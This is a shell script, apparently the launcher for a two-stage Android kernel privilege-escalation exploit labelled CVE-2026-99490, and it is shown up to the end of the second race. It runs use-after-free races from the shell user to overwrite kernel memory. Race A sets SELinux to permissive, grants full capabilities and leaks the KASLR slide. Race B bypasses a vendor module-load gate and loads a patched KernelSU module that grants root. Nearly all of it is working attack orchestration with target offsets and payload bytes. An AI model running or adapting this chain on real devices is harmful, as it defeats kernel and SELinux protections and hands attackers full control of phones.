#!/system/bin/sh
# CVE-2026-99490 / generic 6.6.127 + 6.12 launcher for parsed-profile elevation.
#
# Runs as Stellar's uid-2000 shell.  Two wacom UAF races:
#   race A: selinux_state + cred(cap_permitted) [+ __tracepoint_sys_exit.funcs]
#           -> permissive, full effective caps, optional vr kill-hook off;
#              leaks the KASLR slide and (with hooks_defend) PHLE/NHLE
#   race B: [hooks_defend load_module gate + cred + module_notify_list.head]
#           -> finit_module(allow_shell=1) of the bound manager LKO
# One clean boot = one attempt.  A reclaim miss parks the harness process;
# never kill it, reboot the device instead.
#
# Inputs (in $NAIWA_PAYLOAD_DIR when set, else the directory of $0):
#   profile.txt  gates.env  syms.txt.gz  cve99490  ko_patch
# The backend pushes the chain-matched harness (6.6.127 or 6.12) as
# $DIR/cve99490; everything else comes from gates.env.
# Env overrides:
#   CVE99490_PROFILE  CVE99490_GATES  CVE99490_SYMS
#   NAIWA_ROOT_MANAGER_PACKAGE (default me.weishu.kernelsu)
#   CVE99490_RACEA_TIMEOUT (default 150)  CVE99490_RACEB_TIMEOUT (default 180)
set -u

DIR="${NAIWA_PAYLOAD_DIR:-$(cd "$(dirname "$0")" && pwd)}"
cd "$DIR" || exit 1

PKG="${NAIWA_ROOT_MANAGER_PACKAGE:-me.weishu.kernelsu}"
REL="$(uname -r)"
BASE="/data/local/tmp"
WORK="$DIR/work"
PROFILE="${CVE99490_PROFILE:-$DIR/profile.txt}"
GATES="${CVE99490_GATES:-$DIR/gates.env}"
SYMS="${CVE99490_SYMS:-$DIR/syms.txt.gz}"
HARNESS="$DIR/cve99490"
KOPATCH="$DIR/ko_patch"
BOOT_MARK="$BASE/naiwa-cve99490-parse.boot"
POISON="$BASE/naiwa-cve99490-parse.poison"
LOGA="$WORK/raceA.log"
LOGB="$WORK/raceB.log"
POSA="$WORK/raceA.pos"
POSB="$WORK/raceB.pos"

say() { echo "[99490] $*"; }
fail() { echo "[99490][!] $*"; exit 1; }
poison_fail() {
    echo "$BOOTID" > "$POISON"
    fail "$*"
}

stream_log() {
    [ -f "$1" ] || return 0
    sz="$(wc -c < "$1" 2>/dev/null | tr -d ' \r\n')"
    pos="$(cat "$2" 2>/dev/null | tr -d ' \r\n')"
    case "$sz" in ''|*[!0-9]*) return 0 ;; esac
    case "$pos" in ''|*[!0-9]*) pos=0 ;; esac
    if [ "$sz" -gt "$pos" ]; then
        tail -c +$((pos + 1)) "$1" 2>/dev/null | sed 's/^/[99490] /'
        echo "$sz" > "$2"
    fi
}

SU_PATH=""
su_ok() {
    for S in /system/bin/su /system/xbin/su /data/adb/ksu/bin/su /debug_ramdisk/su; do
        [ -x "$S" ] || continue
        OUT="$(timeout 5 "$S" -c 'id; cat /proc/self/attr/current' 2>&1)"
        echo "$OUT"
        case "$OUT" in
            *uid=0*)
                case "$OUT" in *u:r:ksu:s0*) SU_PATH="$S"; return 0 ;; esac
                ;;
        esac
    done
    return 1
}

find_su() {
    for S in /system/bin/su /system/xbin/su /data/adb/ksu/bin/su /debug_ramdisk/su; do
        [ -x "$S" ] && { echo "$S"; return 0; }
    done
    return 1
}

# 16 hex digits with a 0x prefix, canonical kernel half (0xffff...).
# Hex digits are normalized to lowercase so %X-formatted addresses pass too.
valid_kaddr() {
    _k="$(printf '%s' "$1" | tr 'A-F' 'a-f')"
    case "$_k" in 0X*) _k="0x${_k#0X}" ;; esac
    [ "${#_k}" -eq 18 ] || return 1
    case "$_k" in 0xffff*) ;; *) return 1 ;; esac
    valid_hex "$_k"
}

valid_hex() {
    case "$1" in 0x*) ;; *) return 1 ;; esac
    case "${1#0x}" in ''|*[!0-9a-fA-F]*) return 1 ;; esac
    return 0
}

# Signed hex (0x prefix optional): "0", "0x0", "-0x108", "+0x10".
valid_signed_hex() {
    _v="$1"
    case "$_v" in
        [+-]*) _v="${_v#?}" ;;
    esac
    case "$_v" in
        0x*|0X*) _v="${_v#??}" ;;
    esac
    case "$_v" in ''|*[!0-9a-fA-F]*) return 1 ;; esac
    return 0
}

# ---------------------------------------------------------------- precheck
say "release=$REL manager=$PKG"
[ -x "$HARNESS" ] || fail "missing harness $HARNESS"
[ -x "$KOPATCH" ] || fail "missing ko_patch $KOPATCH"
[ -f "$PROFILE" ] || fail "missing profile $PROFILE"
[ -f "$GATES" ] || fail "missing gates $GATES"
[ -f "$SYMS" ] || fail "missing symbol table $SYMS"

case "$REL" in
    6.6.127*)
        MODGREP='android15-6\.6_kernelsu\.ko'
        MODFALLBACK='android15-6.6_kernelsu.ko'
        KMIPREFIX='6.6.127'
        ;;
    6.18*)
        MODGREP='android17-6\.18_kernelsu\.ko'
        MODFALLBACK='android17-6.18_kernelsu.ko'
        KMIPREFIX='6.18'
        ;;
    6.12*)
        MODGREP='android16-6\.12_kernelsu\.ko'
        MODFALLBACK='android16-6.12_kernelsu.ko'
        KMIPREFIX='6.12'
        ;;
    6.1.172*)
        MODGREP='android14-6\.1_kernelsu\.ko'
        MODFALLBACK='android14-6.1_kernelsu.ko'
        KMIPREFIX='6.1'
        ;;
    5.15*)
        MODGREP='android13-5\.15_kernelsu\.ko'
        MODFALLBACK='android13-5.15_kernelsu.ko'
        KMIPREFIX='5.15'
        ;;
    5.10*)
        MODGREP='android12-5\.10_kernelsu\.ko'
        MODFALLBACK='android12-5.10_kernelsu.ko'
        KMIPREFIX='5.10'
        ;;
    *) fail "this payload is only for 5.10, 5.15, 6.1.172, 6.6.127, 6.12 or 6.18 kernels (device=$REL)" ;;
esac
PROFILE_REL="$(sed -n 's/^release=//p' "$PROFILE" | head -n 1 | tr -d '\r')"
[ "$PROFILE_REL" = "$REL" ] || fail "profile release mismatch: profile=$PROFILE_REL device=$REL"
say "profile skb_site=$(sed -n 's/^skb_site=//p' "$PROFILE" | head -n 1 | tr -d '\r') wacom_sites=$(sed -n 's/^wacom_sites=//p' "$PROFILE" | head -n 1 | tr -d '\r')"

# v3.0.2 6.12.58 gdf8d34 hotfix: old analyzer stored skb_site on the first
# __alloc_skb allocator call (kmem_cache_alloc_node_noprof / kmalloc_size_roundup),
# but this kernel's SKB data allocation is the later
# __kmalloc_node_track_caller_noprof at link 0xffffffc080141424.  The app
# analyzer is fixed and reparsing writes this value; override here as well so
# an already-saved old profile works without another OTA parse.
case "$REL" in
    6.12.58-android16-6-gdf8d34cadbf7-abogki584560711-4k)
        OLD_SKB="$(sed -n 's/^skb_site=//p' "$PROFILE" | head -n 1 | tr -d '\r')"
        if [ -n "$OLD_SKB" ] && [ "$OLD_SKB" != "0xffffffc080141424" ]; then
            tmp="$PROFILE.tmp"
            sed 's/^skb_site=.*/skb_site=0xffffffc080141424/' "$PROFILE" > "$tmp" &&
                mv -f "$tmp" "$PROFILE" &&
                say "profile skb_site hotfix: $OLD_SKB -> 0xffffffc080141424"
        fi
        ;;
esac

# Fast path first: if the manager is already live and su works, this boot is
# already rooted.  A stale one-shot marker from an earlier failed attempt must
# not block the success path; clear it and finish without touching the kernel.
if grep -q '^kernelsu ' /proc/modules 2>/dev/null || [ -d /sys/module/kernelsu ]; then
    if su_ok; then
        say "kernelsu already live and su works"
        rm -f "$BOOT_MARK" "$POISON"
        echo "[+] fake chain complete"
        exit 0
    fi
    fail "kernelsu module already live but su is unusable; reboot required"
fi

BOOTID="$(cat /proc/sys/kernel/random/boot_id 2>/dev/null || true)"
if [ -n "$BOOTID" ] && [ -f "$BOOT_MARK" ] && [ "$(cat "$BOOT_MARK" 2>/dev/null || true)" = "$BOOTID" ]; then
    fail "this boot already ran the 99490 chain; reboot and run once (marker=$BOOT_MARK)"
fi
if [ -f "$BOOT_MARK" ]; then
    rm -f "$BOOT_MARK" "$POISON"
fi
rm -rf "$WORK"
mkdir -p "$WORK" || fail "cannot create $WORK"
chmod 777 "$WORK" 2>/dev/null || true
if [ -f "$POISON" ]; then
    rm -f "$POISON"
    say "cleared previous-boot poison marker"
fi

# Fast path: manager module already live and su verified.  No race needed.
if grep -q '^kernelsu ' /proc/modules 2>/dev/null || [ -d /sys/module/kernelsu ]; then
    if su_ok; then
        say "kernelsu already live and su works"
        echo "[+] fake chain complete"
        rm -rf "$WORK"
        exit 0
    fi
    fail "kernelsu module already live but su is unusable; reboot required"
fi

[ -e /dev/uhid ] || fail "/dev/uhid missing (this payload needs uhid access from shell)"
[ -r /dev/uhid ] && [ -w /dev/uhid ] || fail "/dev/uhid not readable/writable"

# ---------------------------------------------------------------- gates.env
# Shell assignments generated by the app's parsed-profile store (6.6.127/6.12):
#   RELEASE, VERMAGIC, PHLE_SECTION, PHLE_OFF, PHLE_DELTA, NHLE_LINK, VR_LINK,
#   SELINUX_LINK, SELINUX_ENFORCE_OFF, SELINUX_INIT_OFF,
#   SELINUX_POLICYCAP_OFF, CRED_CAP_OFF, GATES_EXPECTED
. "$GATES" || fail "cannot load gates $GATES"

[ -n "${RELEASE:-}" ] || fail "gates.env missing RELEASE"
[ -n "${VERMAGIC:-}" ] || fail "gates.env missing VERMAGIC"
[ -n "${PHLE_SECTION:-}" ] || fail "gates.env missing PHLE_SECTION"
[ -n "${PHLE_OFF:-}" ] || fail "gates.env missing PHLE_OFF"
[ -n "${PHLE_DELTA:-}" ] || fail "gates.env missing PHLE_DELTA"
[ -n "${NHLE_LINK:-}" ] || fail "gates.env missing NHLE_LINK"
[ -n "${VR_LINK:-}" ] || fail "gates.env missing VR_LINK"
[ -n "${SELINUX_LINK:-}" ] || fail "gates.env missing SELINUX_LINK"
[ -n "${SELINUX_ENFORCE_OFF:-}" ] || fail "gates.env missing SELINUX_ENFORCE_OFF"
[ -n "${SELINUX_INIT_OFF:-}" ] || fail "gates.env missing SELINUX_INIT_OFF"
[ -n "${SELINUX_POLICYCAP_OFF:-}" ] || fail "gates.env missing SELINUX_POLICYCAP_OFF"
[ -n "${CRED_CAP_OFF:-}" ] || fail "gates.env missing CRED_CAP_OFF"
[ -n "${GATES_EXPECTED:-}" ] || fail "gates.env missing GATES_EXPECTED"

[ "$RELEASE" = "$REL" ] || fail "gates.env RELEASE '$RELEASE' != device release '$REL'"

# ko_patch emits "<release> SMP preempt mod_unload modversions aarch64".
# The analyzer only accepts kernels with that suffix; verify it here before
# touching the kernel so a mismatch cannot turn into a finit ENOEXEC after
# the boot has been spent.
say "vermagic=$VERMAGIC"
MAGIC_REL="${VERMAGIC%% *}"
MAGIC_SUFFIX="${VERMAGIC#"$MAGIC_REL"}"
case "$REL" in
    6.1.172*|5.15*|5.10*) MAGIC_SUFFIX_WANT=" SMP preempt mod_unload modversions vivo aarch64" ;;
    *) MAGIC_SUFFIX_WANT=" SMP preempt mod_unload modversions aarch64" ;;
esac
[ "$MAGIC_REL" = "$REL" ] || fail "gates.env VERMAGIC release '$MAGIC_REL' != device release '$REL'"
[ "$MAGIC_SUFFIX" = "$MAGIC_SUFFIX_WANT" ] || fail "gates.env VERMAGIC suffix '$MAGIC_SUFFIX' is not '$MAGIC_SUFFIX_WANT'; ko_patch would emit an incompatible vermagic (ENOEXEC); refusing before race A"

case "$PHLE_SECTION" in
    ''|*[!A-Za-z0-9._-]*) fail "bad PHLE_SECTION '$PHLE_SECTION' in gates.env" ;;
esac
valid_hex "$PHLE_OFF" || fail "bad PHLE_OFF '$PHLE_OFF' in gates.env (hex, e.g. 0x308)"
valid_signed_hex "$PHLE_DELTA" || fail "bad PHLE_DELTA '$PHLE_DELTA' in gates.env (signed hex, e.g. 0x0 or -0x108)"
valid_hex "$CRED_CAP_OFF" || fail "bad CRED_CAP_OFF '$CRED_CAP_OFF' in gates.env (hex, e.g. 0x38)"
PHLE_OFF_N=$((PHLE_OFF))
[ "$PHLE_OFF_N" -ge 0 ] && [ "$PHLE_OFF_N" -le 4194304 ] || fail "PHLE_OFF '$PHLE_OFF' out of range (0..0x400000)"
PHLE_DELTA_N=$((PHLE_DELTA))
[ "$PHLE_DELTA_N" -ge -16777216 ] && [ "$PHLE_DELTA_N" -le 16777216 ] || fail "PHLE_DELTA '$PHLE_DELTA' out of range (+-0x1000000)"
CRED_OFF_N=$((CRED_CAP_OFF))
[ "$CRED_OFF_N" -ge 0 ] && [ "$CRED_OFF_N" -le 512 ] || fail "CRED_CAP_OFF '$CRED_CAP_OFF' out of range (0..0x200); refusing to write past cred"

[ "$SELINUX_ENFORCE_OFF" = "0" ] || fail "SELINUX_ENFORCE_OFF must be 0 (got '$SELINUX_ENFORCE_OFF')"
case "$REL" in
    6.1.172*|5.15*|5.10*)
        [ "$SELINUX_INIT_OFF" = "2" ] || fail "$REL SELINUX_INIT_OFF must be 2 (got '$SELINUX_INIT_OFF')"
        [ "$SELINUX_POLICYCAP_OFF" = "3" ] || fail "$REL SELINUX_POLICYCAP_OFF must be 3 (got '$SELINUX_POLICYCAP_OFF')"
        ;;
    *)
        [ "$SELINUX_INIT_OFF" = "1" ] || fail "SELINUX_INIT_OFF must be 1 (got '$SELINUX_INIT_OFF')"
        [ "$SELINUX_POLICYCAP_OFF" = "2" ] || fail "SELINUX_POLICYCAP_OFF must be 2 (got '$SELINUX_POLICYCAP_OFF')"
        ;;
esac
case "$GATES_EXPECTED" in
    0|1) ;;
    *) fail "bad GATES_EXPECTED '$GATES_EXPECTED' in gates.env (expected 0 or 1)" ;;
esac

has_hd=0
if [ -d /sys/module/hooks_defend ]; then has_hd=1; fi
has_vr=0
if [ -d /sys/module/vr ]; then has_vr=1; fi
say "gates: phle_section=$PHLE_SECTION phle_off=$PHLE_OFF phle_delta=$PHLE_DELTA expected=$GATES_EXPECTED"
say "gates: selinux=$SELINUX_LINK nhle=$NHLE_LINK vr=$VR_LINK cred_off=$CRED_CAP_OFF"
say "runtime gates: has_hd=$has_hd has_vr=$has_vr"
if [ "$GATES_EXPECTED" = "1" ] && [ "$has_hd" -ne 1 ]; then
    say "warning: gates.env expects hooks_defend but /sys/module/hooks_defend is absent; race B will only clear cred"
fi

valid_kaddr "$SELINUX_LINK" || fail "bad SELINUX_LINK '$SELINUX_LINK' in gates.env"
if [ "$has_vr" -eq 1 ] || [ "$has_hd" -eq 1 ]; then
    valid_kaddr "$VR_LINK" || fail "bad VR_LINK '$VR_LINK' in gates.env"
fi
if [ "$has_hd" -eq 1 ]; then
    valid_kaddr "$NHLE_LINK" || fail "bad NHLE_LINK '$NHLE_LINK' in gates.env"
fi

# ---------------------------------------------------------------- manager ksud
APK="$(pm path "$PKG" 2>/dev/null | sed -n 's/^package://p' | head -n 1)"
if [ -z "$APK" ]; then
    for F in /data/app/*/"$PKG"-*/base.apk /data/app/*/"$PKG"/base.apk; do
        [ -r "$F" ] && APK="$F" && break
    done
fi
say "manager apk=${APK:-not-found}"

KSUD="$WORK/ksud"
KSUD_SRC=""
if [ -n "$APK" ]; then
    ADIR="$(dirname "$APK")"
    for LD in "$ADIR/lib/arm64" "$ADIR/lib/arm64-v8a"; do
        [ -d "$LD" ] || continue
        for F in "$LD"/*.so; do
            [ -f "$F" ] || continue
            SZ="$(wc -c < "$F" 2>/dev/null || echo 0)"
            [ "$SZ" -ge 2000000 ] || continue
            cp -f "$F" "$KSUD" 2>/dev/null || continue
            chmod 755 "$KSUD" 2>/dev/null || continue
            if timeout 5 "$KSUD" --version 2>/dev/null | grep -qiE 'uapi|ksud|kernelsu|sukisu'; then
                KSUD_SRC="$KSUD"
                break
            fi
            rm -f "$KSUD"
        done
        [ -n "$KSUD_SRC" ] && break
    done
fi
if [ -z "$KSUD_SRC" ]; then
    for F in /data/adb/ksu/bin/ksud /data/adb/ksud; do
        if [ -x "$F" ] && timeout 5 "$F" --version 2>/dev/null | grep -q uapi; then
            KSUD_SRC="$F"
            break
        fi
    done
fi
if [ -z "$KSUD_SRC" ] && [ -n "$APK" ] && command -v unzip >/dev/null 2>&1; then
    for Z in \
        lib/arm64-v8a/librtcnetjmwt.so \
        lib/arm64/librtcnetjmwt.so \
        lib/arm64-v8a/libksud.so \
        lib/arm64-v8a/libksud_lib.so \
        lib/arm64-v8a/libksud64.so \
        lib/arm64-v8a/libksu.so \
        lib/arm64/libksud.so; do
        unzip -p "$APK" "$Z" > "$KSUD" 2>/dev/null
        if [ -s "$KSUD" ] && chmod 755 "$KSUD" 2>/dev/null &&
            timeout 5 "$KSUD" --version 2>/dev/null | grep -qiE 'uapi|ksud|kernelsu|sukisu'; then
            KSUD_SRC="$KSUD"
            break
        fi
        rm -f "$KSUD"
    done
fi
[ -n "$KSUD_SRC" ] || fail "manager ksud not found/executable (pkg=$PKG apk=${APK:-none})"
[ "$KSUD_SRC" = "$KSUD" ] || cp -f "$KSUD_SRC" "$KSUD"
chmod 755 "$KSUD"
say "ksud=$KSUD_SRC"

# Some SukiSU Nova builds embed a slightly different 6.12/6.6 KO name;
# accept the same KMI family if the exact grep misses.
MODNAME="$(grep -a -o "$MODGREP" "$KSUD" 2>/dev/null | head -n 1)"
if [ -z "$MODNAME" ]; then
    case "$REL" in
        6.18*) MODNAME="$(grep -a -o 'android17-6\.18[A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)" ;;
        6.12*) MODNAME="$(grep -a -o 'android16-6\.12[A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)" ;;
        6.1.172*) MODNAME="$(grep -a -o 'android14-6\.[0-9][A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)" ;;
        5.15*) MODNAME="$(grep -a -o 'android13-5\.15[A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)" ;;
        5.10*) MODNAME="$(grep -a -o 'android12-5\.10[A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)" ;;
        *) MODNAME="$(grep -a -o 'android15-6\.6[A-Za-z0-9_.-]*\.ko' "$KSUD" 2>/dev/null | head -n 1)" ;;
    esac
fi
[ -n "$MODNAME" ] || MODNAME="$MODFALLBACK"
say "extracting $MODNAME"
"$KSUD" debug extract-binary "$MODNAME" "$WORK/manager.ko" > "$WORK/extract.log" 2>&1
EXTRACT_RC=$?
cat "$WORK/extract.log"
if [ "$EXTRACT_RC" -ne 0 ] || [ ! -s "$WORK/manager.ko" ]; then
    say "ksud debug extract-binary unavailable (rc=$EXTRACT_RC); trying ko_extract"
    if [ -x "$DIR/ko_extract" ]; then
        "$DIR/ko_extract" "$KSUD" "$WORK/manager.ko" "$KMIPREFIX" > "$WORK/ko_extract.log" 2>&1
        EXTRACT_RC=$?
        cat "$WORK/ko_extract.log"
    else
        say "ko_extract missing in payload dir"
    fi
fi
[ "$EXTRACT_RC" -eq 0 ] && [ -s "$WORK/manager.ko" ] || fail "manager LKO extraction failed (rc=$EXTRACT_RC)"
case "$REL" in
    6.1.172*)
        KO_SZ="$(wc -c < "$WORK/manager.ko" 2>/dev/null | tr -d ' \r\n')"
        case "$KO_SZ" in
            ''|*[!0-9]*) KO_SZ=0 ;;
        esac
        [ "$KO_SZ" -ge 460000 ] || fail "KernelSU LKO too old/incompatible on 6.1.172 (size=$KO_SZ, need >=460000); update KernelSU or use SukiSU Nova; no kernel writes were made"
        ;;
esac

# ---------------------------------------------------------------- symbol table
# gunzip syms.txt.gz -> syms.txt.  A plain (uncompressed) override is also
# accepted.  Validate before race A: a bad table must not spend the boot.
if gzip -dc "$SYMS" > "$WORK/syms.txt" 2>/dev/null && [ -s "$WORK/syms.txt" ]; then
    :
else
    rm -f "$WORK/syms.txt"
    cp -f "$SYMS" "$WORK/syms.txt" || fail "symbol table copy failed"
fi
[ -s "$WORK/syms.txt" ] || fail "symbol table $SYMS is empty"
grep -q '^_text 0x' "$WORK/syms.txt" 2>/dev/null || fail "symbol table $SYMS looks invalid (no '_text 0x...' line)"

# ---------------------------------------------------------------- race A env
# selinux_state first 8 bytes: [enforcing=0, initialized=1, policycap0..5]
readcap() {
    v="$(cat "/sys/fs/selinux/policy_capabilities/$1" 2>/dev/null | tr -d ' \r\n')"
    if [ "$v" = "1" ]; then echo 01
    elif [ "$v" = "0" ]; then echo 00
    else echo xx; fi
}
C1="$(readcap network_peer_controls)"
C2="$(readcap open_perms)"
C3="$(readcap extended_socket_class)"
C4="$(readcap always_check_network)"
C5="$(readcap cgroup_seclabel)"
C6="$(readcap nnp_nosuid_transition)"
SEL8="0001${C1}${C2}${C3}${C4}${C5}${C6}"
case "$SEL8" in
    *x*)
        SEL8="0000000000000000"
        say "warning: selinux policy_capabilities unreadable; using zeros8 fallback"
        ;;
esac
CAPS8="ffffffffff010000"
Z8="0000000000000000"
say "selinux8=$SEL8"

if [ "$has_vr" -eq 1 ] || [ "$has_hd" -eq 1 ]; then
    WA_TARGETS="s$SELINUX_LINK,cred+0x0,s$VR_LINK"
    WA_SPECS="0:32:2,64:32:2,128:32:2"
    WA_DATA="${SEL8}${CAPS8}${Z8}"
else
    WA_TARGETS="s$SELINUX_LINK,cred+0x0"
    WA_SPECS="0:32:2,64:32:2"
    WA_DATA="${SEL8}${CAPS8}"
fi

if [ "$has_hd" -eq 1 ]; then
    WB_SPECS="0:32:2,64:32:2,128:32:2"
    WB_DATA="${Z8}${CAPS8}${Z8}"
else
    WB_SPECS="0:32:2"
    WB_DATA="${CAPS8}"
fi

cat > "$WORK/raceA.sh" <<EOF
#!/system/bin/sh
export CVE99490_PROFILE='$PROFILE'
export WACOM_99490_RACE=1 WORKTOUCH_RACE=1 WTRACE_UDP=1
export P3_CREDLEAK=1 P3_WOFF=$CRED_CAP_OFF P3_WRSIZE=0 P3_WMULTI=1
export P3_WTARGETS='$WA_TARGETS'
export P3_WSPECS='$WA_SPECS'
export P3_WDATA='$WA_DATA'
export P3_SETUID=1 P3_SKIP_SETUID=1
export P3_GATE_LEAK=1 P3_GATE_INFO=1
export P3_PHASE4_MS=400 P3_PHASE4_SIG=1 P3_PHASE4_QUIET_MS=30
export P3_POSTREPORT_MS=60 P3_POSTREPORT_POLL=1 P3_REPORT_RETRY=2 P3_REPORT_RETRY_MS=60
export P3_TEAR_POLL=1 P3_MISS_HOLD_MS=150 P3_CLEANDELAY_MS=200 P3_CRED_TRIES=3
export P99490_PHLE_SECTION='$PHLE_SECTION' P99490_PHLE_OFF='$PHLE_OFF' P99490_PHLE_DELTA='$PHLE_DELTA'
export P99490_NHLE_LINK='$NHLE_LINK' P99490_VR_LINK='$VR_LINK'
exec '$HARNESS' worktouch_race 4000
EOF
chmod 755 "$WORK/raceA.sh"

# Mark the boot before the one-shot trigger; failures from here need a reboot.
if [ -n "$BOOTID" ]; then
    echo "$BOOTID" > "$BOOT_MARK"
fi

say "starting race A"
: > "$LOGA"
: > "$POSA"
if command -v setsid >/dev/null 2>&1; then
    setsid sh "$WORK/raceA.sh" </dev/null >"$LOGA" 2>&1 &
else
    sh "$WORK/raceA.sh" </dev/null >"$LOGA" 2>&1 &
fi
echo "$!" > "$WORK/raceA.pid"

RACEA_LIMIT="${CVE99490_RACEA_TIMEOUT:-150}"
RACEA_WAITED=0
RACEA_TICKS=$((RACEA_LIMIT * 2))
while [ "$RACEA_WAITED" -lt "$RACEA_TICKS" ]; do
    stream_log "$LOGA" "$POSA"
    if grep -q 'WTRACE=reclaim_miss_hold' "$LOGA" 2>/dev/null; then
        stream_log "$LOGA" "$POSA"
        poison_fail "race A reclaim miss: this boot is poisoned. Reboot required; do not kill the parked process."
    fi
    if grep -q 'WTRACE done' "$LOGA" 2>/dev/null; then
        break
    fi
    if grep -qE 'WTRACE multi target rejected|^refusing:|slide: no|cred leak failed|address verification failed|leak incomplete|profile release mismatch|CVE99490_PROFILE is required|WTRACE=reclaim_miss_hold' "$LOGA" 2>/dev/null; then
        break
    fi
    sleep 0.25
    RACEA_WAITED=$((RACEA_WAITED + 1))
done
stream_log "$LOGA" "$POSA"

if ! grep -q 'WTRACE reclaim=true' "$LOGA" 2>/dev/null; then
    if grep -q 'WTRACE=reclaim_miss_hold' "$LOGA" 2>/dev/null; then
        poison_fail "race A reclaim miss: reboot required; do not kill the parked process"
    fi
    if [ "$RACEA_WAITED" -ge "$RACEA_TICKS" ]; then
        fail "race A did not finish within ${RACEA_LIMIT}s; NOT killing (it may be parked). Reboot the device."
    fi
    fail "race A failed; see $LOGA (boot is spent — reboot required)"
fi

sleep 1

SLIDE="$(sed -n 's/^WTRACE pad=.*slide=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | head -n 1)"
PHLE=""
NHLE=""
VR=""
if [ "$has_hd" -eq 1 ]; then
    PHLE="$(sed -n -e 's/^WTRACE GATEINFO .*phle=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' \
        -e 's/^WTRACE GATELEAK .*phle=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | tail -n 1)"
    NHLE="$(sed -n -e 's/^WTRACE GATEINFO .*nhle=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' \
        -e 's/^WTRACE GATELEAK .*nhle=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | tail -n 1)"
    VR="$(sed -n -e 's/^WTRACE GATEINFO .*vr=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' \
        -e 's/^WTRACE GATELEAK .*vr=0x\([0-9a-f][0-9a-f]*\).*/0x\1/p' "$LOGA" | tail -n 1)"
fi
say "leak: slide=${SLIDE:-?} phle=${PHLE:-?} nhle=${NHLE:-?} vr=${VR:-?}"
[ -n "$SLIDE" ] || poison_fail "race A succeeded but slide was not found in $LOGA; boot is spent — reboot required"
valid_hex "$SLIDE" || poison_fail "bad slide '$SLIDE' in $LOGA; boot is spent — reboot required"
if [ "$has_hd" -eq 1 ]; then
    valid_kaddr "$PHLE" || poison_fail "race A did not leak phle (GATEINFO/GATELEAK); boot is spent — reboot required"
    valid_kaddr "$NHLE" || poison_fail "bad nhle '$NHLE' leaked by race A; boot is spent — reboot required"
    valid_kaddr "$VR" || poison_fail "bad vr '$VR' leaked by race A; boot is spent — reboot required"
fi
if grep -q 'WTRACE SETUID cap_perm_read=0x0' "$LOGA" 2>/dev/null; then
    poison_fail "race A cred write did not land (CapPrm=0); boot is spent — reboot required"
fi
if grep -q 'WTRACE SETUID capset_rc=0' "$LOGA" 2>/dev/null; then
    say "race A capabilities raised"
else
    say "warning: race A capset rc not 0 or missing; gate reads may fail"
fi
say "gate info ok"

# ---------------------------------------------------------------- bind KO
"$KOPATCH" "$WORK/manager.ko" "$WORK/ko_bound.ko" "$WORK/syms.txt" "$SLIDE" "$REL" > "$WORK/ko_patch.log" 2>&1
PATCH_RC=$?
cat "$WORK/ko_patch.log"
[ "$PATCH_RC" -eq 0 ] && [ -s "$WORK/ko_bound.ko" ] \
    && grep -q 'PATCHED=' "$WORK/ko_patch.log" && grep -q 'MISSING=0' "$WORK/ko_patch.log" \
    || poison_fail "KO bind failed (rc=$PATCH_RC) — boot is spent; reboot required"

# ---------------------------------------------------------------- race B env
if [ "$has_hd" -eq 1 ]; then
    WB_TARGETS="$PHLE,cred+0x0,$NHLE"
else
    WB_TARGETS="cred+0x0"
fi

cat > "$WORK/raceB.sh" <<EOF
#!/system/bin/sh
export CVE99490_PROFILE='$PROFILE'
export WACOM_99490_RACE=1 WORKTOUCH_RACE=1 WTRACE_UDP=1
export P3_CREDLEAK=1 P3_WOFF=$CRED_CAP_OFF P3_WRSIZE=0 P3_WMULTI=1
export P3_WTARGETS='$WB_TARGETS'
export P3_WSPECS='$WB_SPECS'
export P3_WDATA='$WB_DATA'
export P3_SETUID=1 P3_SKIP_SETUID=1
export P3_PHASE4_MS=400 P3_PHASE4_SIG=1 P3_PHASE4_QUIET_MS=30
export P3_POSTREPORT_MS=60 P3_POSTREPORT_POLL=1 P3_REPORT_RETRY=2 P3_REPORT_RETRY_MS=60
export P3_TEAR_POLL=1 P3_MISS_HOLD_MS=150 P3_CLEANDELAY_MS=200 P3_CRED_TRIES=3
export P3_FILE='$WORK/ksud:/data/adb/ksud,$WORK/ksud:/data/adb/ksu/bin/ksud'
export P3_FINIT='$WORK/ko_bound.ko' P3_FINIT_ARGS='allow_shell=1'
exec '$HARNESS' worktouch_race 4000
EOF
chmod 755 "$WORK/raceB.sh"

say "starting race B"
: > "$LOGB"
: > "$POSB"
if command -v setsid >/dev/null 2>&1; then
    setsid sh "$WORK/raceB.sh" </dev/null >"$LOGB" 2>&1 &
else
    sh "$WORK/raceB.sh" </dev/null >"$LOGB" 2>&1 &
fi
echo "$!" > "$WORK/raceB.pid"

RACEB_LIMIT="${CVE99490_RACEB_TIMEOUT:-180}"
RACEB_WAITED=0
RACEB_TICKS=$((RACEB_LIMIT * 2))
while [ "$RACEB_WAITED" -lt "$RACEB_TICKS" ]; do
    stream_log "$LOGB" "$POSB"
    if grep -q 'WTRACE=reclaim_miss_hold' "$LOGB" 2>/dev/null; then
        stream_log "$LOGB" "$POSB"
        poison_fail "race B reclaim miss: this boot is poisoned. Reboot required; do not kill the parked process."
    fi
    if grep -q 'WTRACE done' "$LOGB" 2>/dev/null; then
        break
    fi
    if grep -qE 'WTRACE multi target rejected|^refusing:|slide: no|cred leak failed|address verification failed|leak incomplete|profile release mismatch|CVE99490_PROFILE is required|WTRACE=reclaim_miss_hold' "$LOGB" 2>/dev/null; then
        break
    fi
    sleep 0.25
    RACEB_WAITED=$((RACEB_WAITED + 1))
done
stream_log "$LOGB" "$POSB"

if ! grep -q 'WTRACE reclaim=true' "$LOGB" 2>/dev/null; then
    if grep -q 'WTRACE=reclaim_miss_hold' "$LOGB" 2>/dev/null; then
        poison_fail "race B reclaim miss: reboot required; do not kill the parked process"
    fi
    if [ "$RACEB_WAITED" -ge "$RACEB_TICKS" ]; then
        fail "race B did not finish within ${RACEB_LIMIT}s; NOT killing (it may be parked). Reboot the device."
    fi
    fail "race B failed; see $LOGB (boot is spent — reboot required)"
fi

